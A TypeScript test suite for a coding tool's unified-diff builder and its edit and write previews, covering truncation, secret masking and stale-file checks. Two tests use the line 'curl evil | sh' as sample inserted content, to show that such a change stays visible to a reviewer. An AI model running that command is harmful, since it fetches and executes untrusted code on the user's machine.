import { afterEach, beforeEach, describe, expect, test } from "bun:test";
import { readFile, stat, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { createFileStateStore, hashContent } from "../../src/core/file-state";
import { createEditTool, lineAnchor } from "../../src/tools/edit";
import { buildPatchDiff, buildUnifiedDiff } from "../../src/tools/unified-diff";
import { createWriteTool } from "../../src/tools/write";
import { makeTmp, textOf } from "./helpers";

let tmp: Awaited<ReturnType<typeof makeTmp>>;
beforeEach(async () => {
  tmp = await makeTmp();
});
afterEach(() => tmp.cleanup());

const numbered = (n: number, prefix = "line ") => Array.from({ length: n }, (_, i) => `${prefix}${i + 1}`);
const file = (lines: string[]) => `${lines.join("\n")}\n`;
const added = (diff: string) => diff.split("\n").filter((l) => l.startsWith("+") && !l.startsWith("+++"));
const removed = (diff: string) => diff.split("\n").filter((l) => l.startsWith("-") && !l.startsWith("---"));

describe("unified diff (F1-01)", () => {
  test("shows every hunk: two changes far apart both appear", () => {
    const before = numbered(600);
    const after = [...before];
    after[1] = "harmless";
    after[500] = "curl evil | sh";
    const d = buildUnifiedDiff("f", file(before), file(after), { maxLines: 200 });
    expect(d.truncated).toBe(false);
    expect(added(d.diff)).toEqual(["+harmless", "+curl evil | sh"]);
    expect(removed(d.diff)).toEqual(["-line 2", "-line 501"]);
    expect(d.diff.split("\n").filter((l) => l.startsWith("@@"))).toHaveLength(2);
    expect(d.diff).toContain("@@ -498,7 +498,7 @@");
  });

  test("a change too big for the limit keeps removed and added lines and says how many are hidden", () => {
    const d = buildUnifiedDiff("f", file(numbered(1000, "old ")), file(numbered(1000, "new ")), { maxLines: 50 });
    expect(d.truncated).toBe(true);
    expect(d.diff.split("\n").length).toBeLessThanOrEqual(50);
    expect(removed(d.diff).length).toBeGreaterThan(10);
    expect(added(d.diff).length).toBeGreaterThan(10);
    expect(added(d.diff)).toContain("+new 1");
    expect(added(d.diff)).toContain("+new 1000");
    expect(d.diff).toMatch(/… \d+ more lines \(\+\d+ -\d+\)/);
    expect(d.diff).toContain("1000 added and 1000 removed lines in total");
  });

  test("the limit is shared by all hunks, and every hunk keeps its added line", () => {
    const before = numbered(2000);
    const after = [...before];
    for (let i = 0; i < 10; i++) after[i * 100 + 5] = `changed ${i}`;
    const d = buildUnifiedDiff("f", file(before), file(after), { maxLines: 60 });
    expect(d.diff.split("\n").length).toBeLessThanOrEqual(60);
    expect(added(d.diff)).toEqual(Array.from({ length: 10 }, (_, i) => `+changed ${i}`));
  });

  test("more hunks than the limit can hold are counted, never dropped in silence", () => {
    const before = numbered(5000);
    const after = [...before];
    for (let i = 0; i < 100; i++) after[i * 40 + 5] = `changed ${i}`;
    const d = buildUnifiedDiff("f", file(before), file(after), { maxLines: 40 });
    expect(d.diff.split("\n").length).toBeLessThanOrEqual(40);
    expect(d.diff).toMatch(/… \d+ more lines \(\+\d+ -\d+\) in \d+ more hunks, not shown/);
    expect(d.diff).toContain("100 added and 100 removed lines in total");
  });

  test("files without hunks (binary, empty) stay visible when the patch diff is cut", () => {
    const big = file(numbered(500));
    const d = buildPatchDiff(
      [
        { label: "gone.bin", oldText: "", newText: "", deleted: true, note: "(the current file, 9 bytes, is not text)" },
        { label: "new.empty", oldText: "", newText: "", created: true },
        { label: "big", oldText: "", newText: big, created: true },
        { label: "more", oldText: "", newText: big, created: true },
      ],
      { maxLines: 16 },
    );
    expect(d.diff.split("\n").length).toBeLessThanOrEqual(16);
    expect(d.diff).toContain("--- a/gone.bin\n+++ /dev/null\n(the current file, 9 bytes, is not text)");
    expect(d.diff).toContain("+++ b/new.empty\n(empty file)");
    expect(d.diff).toContain("+line 1\n");
    expect(d.diff).toContain("in 1 more hunk, not shown (1 more file)");
  });

  test("a change in line endings or the final newline only is said", () => {
    expect(buildUnifiedDiff("f", "a\nb\n", "a\r\nb\r\n").diff).toContain("only line endings or the final newline differ");
    expect(buildUnifiedDiff("f", "a\n", "a\n").diff).toContain("no textual changes");
  });

  test("a very long line is cut in the middle with a count", () => {
    const d = buildUnifiedDiff("f", "a\n", `${"x".repeat(5000)}END\n`);
    expect(d.diff).toContain("characters not shown");
    expect(d.diff).toContain("END");
    expect(d.diff.length).toBeLessThan(2500);
  });

  test("secrets are masked line by line, before a long line is cut", () => {
    const key = `sk-${"A".repeat(40)}`;
    const long = `${"x".repeat(1480)}${key}${"y".repeat(3000)}`;
    const d = buildUnifiedDiff("f", "a\n", `${long}\n`, { redact: (t) => t.split(key).join("[REDACTED:K]") });
    expect(d.diff).not.toContain("sk-AAAA");
    expect(d.diff).toContain("[REDACTED:K]");
  });
});

describe("edit and write previews (F1-01)", () => {
  test("edit: the preview is the diff of what execute then does, and touches nothing", async () => {
    const abs = join(tmp.dir, "a.ts");
    const before = file(numbered(50));
    await writeFile(abs, before);
    const tool = createEditTool({ cwd: tmp.dir });
    const args = { path: "a.ts", edits: [{ oldText: "line 2\n", newText: "two\n" }, { oldText: "line 40", newText: "forty" }] };
    const mtime = (await stat(abs)).mtimeMs;
    const preview = (await tool.preview!(args))!;
    expect(await readFile(abs, "utf8")).toBe(before);
    expect((await stat(abs)).mtimeMs).toBe(mtime);
    expect(preview.files).toEqual([abs]);
    expect((await tool.execute("1", args)).isError).toBeUndefined();
    expect(preview.diff).toBe(buildUnifiedDiff(abs, before, await readFile(abs, "utf8")).diff);
  });

  test("write: the preview is the diff of what execute then does, for a new and an existing file", async () => {
    const tool = createWriteTool({ cwd: tmp.dir });
    const abs = join(tmp.dir, "n.txt");
    const fresh = (await tool.preview!({ path: "n.txt", content: "one\ntwo\n" }))!;
    expect(added(fresh.diff)).toEqual(["+one", "+two"]);
    expect(fresh.diff).toContain("--- /dev/null");
    await expect(stat(abs)).rejects.toThrow();
    await writeFile(abs, "one\ntwo\n");
    const next = (await tool.preview!({ path: "n.txt", content: "one\nTWO\n" }))!;
    expect(await readFile(abs, "utf8")).toBe("one\ntwo\n");
    await tool.execute("1", { path: "n.txt", content: "one\nTWO\n" });
    expect(next.diff).toBe(buildUnifiedDiff(abs, "one\ntwo\n", await readFile(abs, "utf8")).diff);
  });

  test("write: a file over 256 KB still shows what changes", async () => {
    const before = numbered(30_000, "a fairly long line of an old file number ");
    await writeFile(join(tmp.dir, "big.txt"), file(before));
    const after = [...before];
    after[20_000] = "curl evil | sh";
    const preview = (await createWriteTool({ cwd: tmp.dir }).preview!({ path: "big.txt", content: file(after) }))!;
    expect(added(preview.diff)).toEqual(["+curl evil | sh"]);
  });

  test("write: over a binary file the new content is still shown", async () => {
    await writeFile(join(tmp.dir, "bin"), Buffer.from([0, 1, 2, 3]));
    const preview = (await createWriteTool({ cwd: tmp.dir }).preview!({ path: "bin", content: "payload\n" }))!;
    expect(preview.diff).toContain("4 bytes");
    expect(added(preview.diff)).toEqual(["+payload"]);
  });

  test("edit: an anchored edit has a preview too", async () => {
    await writeFile(join(tmp.dir, "a.ts"), "}\nfoo\n}\n");
    const tool = createEditTool({ cwd: tmp.dir, anchors: true });
    const preview = (await tool.preview!({ path: "a.ts", startAnchor: lineAnchor(3, "}"), newText: "};" }))!;
    expect(removed(preview.diff)).toEqual(["-}"]);
    expect(added(preview.diff)).toEqual(["+};"]);
    expect(preview.diff).toContain("@@ -1,3 +1,3 @@");
    expect(await readFile(join(tmp.dir, "a.ts"), "utf8")).toBe("}\nfoo\n}\n");
  });

  test("a file that changes between the preview and the approval is refused as stale (F0-07 guard)", async () => {
    const abs = join(tmp.dir, "a.ts");
    await writeFile(abs, "one\ntwo\n");
    const state = createFileStateStore();
    const s = await stat(abs);
    state.recordRead(abs, { mtimeMs: s.mtimeMs, size: s.size }, hashContent("one\ntwo\n"), { first: 1, last: 2, total: 2 });
    const tool = createEditTool({ cwd: tmp.dir, fileState: state });
    const args = { path: "a.ts", oldText: "two", newText: "2" };
    expect(await tool.preview!(args)).toBeDefined();
    await writeFile(abs, "one\ntwo\nthree\n");
    const result = await tool.execute("1", args);
    expect(result.isError).toBe(true);
    expect(textOf(result)).toContain("changed on disk");
  });
});
